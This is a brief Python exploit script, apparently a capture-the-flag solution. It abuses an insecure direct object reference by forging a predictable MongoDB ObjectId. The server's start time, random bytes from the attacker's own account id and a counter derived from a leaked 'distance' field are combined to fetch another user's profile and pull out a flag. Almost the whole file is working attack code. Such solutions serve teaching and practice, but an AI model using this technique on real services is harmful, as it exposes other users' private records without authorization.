# IDOR on /profile/:id with a predictable MongoDB ObjectId: start timestamp (public) + random bytes from our own
# id + counter (ours minus the "distance" the register response leaks)
import sys, re, json, urllib.request, urllib.parse, os
base = sys.argv[1].rstrip('/')
ts = int(urllib.request.urlopen(base + '/starttime').read().decode().strip())
for _ in range(2):  # a register can hit the 20-user reset and answer 400; retry once
    try:
        r = json.loads(urllib.request.urlopen(base + '/register', urllib.parse.urlencode(
            {'username': 'p' + os.urandom(4).hex(), 'password': 'phantom'}).encode()).read())
        break
    except urllib.error.HTTPError:
        continue
uid, dist = r['userId'], r['distance']
first = '%08x' % ts + uid[8:18] + '%06x' % ((int(uid[18:], 16) - dist) & 0xffffff)
body = urllib.request.urlopen(base + '/profile/' + first).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + first + ' ' + body[:300])
print(m.group(0))
